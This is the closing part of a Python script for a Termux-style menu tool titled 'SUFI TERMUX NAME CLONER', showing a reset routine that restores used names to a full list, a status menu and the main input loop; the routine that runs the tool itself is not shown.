        return
    ans = input(f"\nMove {state['used']:,} used names back to the full list? [y/N]: ").strip().lower()
    if ans not in ("y", "yes"):
        return
    print("[i] Rebuilding full list...", flush=True)
    used_rows = read_rows(USED_FILE)
    remaining = rewrite_full_with_restore(used_rows)
    with open(USED_FILE, "w", encoding="utf-8", newline="\n") as f:
        f.write(USED_HEADER)
    clear_pending()
    state["remaining"] = remaining
    state["used"] = 0
    save_state(remaining, 0)
    print(f"[+] Restored. Remaining: {remaining:,} | Used: 0")
    input("Press Enter...")


def print_menu(state):
    line = "=" * 58
    print("\033[2J\033[H", end="")
    print(line)
    print("             SUFI TERMUX NAME CLONER")
    print(line)
    print(f"  Names left to run : {state['remaining']:,}")
    print(f"  Used names        : {state['used']:,}")
    print(f"  Full list         : {FULL_FILE.name} ({FULL_FILE.stat().st_size / 1048576:.1f} MB)")
    print("-" * 58)
    print("  [1] Run tool")
    print("  [2] Reset (move used names back to full list)")
    print("  [0] Exit")
    print(line)


def main():
    if not FULL_FILE.exists():
        print(f"[!] Missing {FULL_FILE.name}. Put it next to this script.")
        return 1

    print("[i] Loading name list state...", flush=True)
    rem, used = load_state()
    state = {"remaining": rem, "used": used}

    while True:
        print_menu(state)
        try:
            choice = input("Choose [1/2/0] [Default: 1]: ").strip().lower()
        except EOFError:
            print("\nBye.")
            break
        if not choice:
            choice = "1"
        if choice in ("0", "q", "exit"):
            print("Bye.")
            break
        elif choice in ("1", "run"):
            run_tool(state)
        elif choice in ("2", "reset"):
            reset_all(state)
        else:
            print("[!] Choose 1, 2 or 0.")
            input("Press Enter...")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\nBye.")
        sys.exit(0)
